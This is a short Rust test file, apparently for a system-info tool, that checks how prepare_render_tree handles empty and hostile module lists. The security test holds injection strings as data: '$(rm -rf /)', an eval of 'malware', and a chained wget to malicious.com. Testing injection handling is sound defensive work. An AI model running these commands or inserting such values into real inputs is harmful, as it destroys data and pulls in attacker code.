use super::*;
use crate::config::Config;
use crate::info::Info;

// Prepare render tree empty.
#[test]
fn test_prepare_render_tree_empty() {
    let config = Config::default();
    let info = Info::with_config(&config, false).0;
    let modules = vec![];

    let nodes = prepare_render_tree(&info, &modules, &config);
    assert!(nodes.is_empty());
}

// Security malicious module injection.
#[test]
fn test_security_malicious_module_injection() {
    let config = Config::default();
    let info = Info::with_config(&config, false).0;

    // Cybersec: test malicious module injection
    let malicious_modules = vec![
        ModuleConfig::Simple("$(rm -rf /)".to_string()),
        ModuleConfig::Simple("eval('malware')".to_string()),
        ModuleConfig::Simple("os_name; wget http://malicious.com".to_string()),
        ModuleConfig::Simple("A".repeat(10_000)), // Test against overflows
    ];

    let nodes = prepare_render_tree(&info, &malicious_modules, &config);

    assert!(nodes.len() <= malicious_modules.len());
}
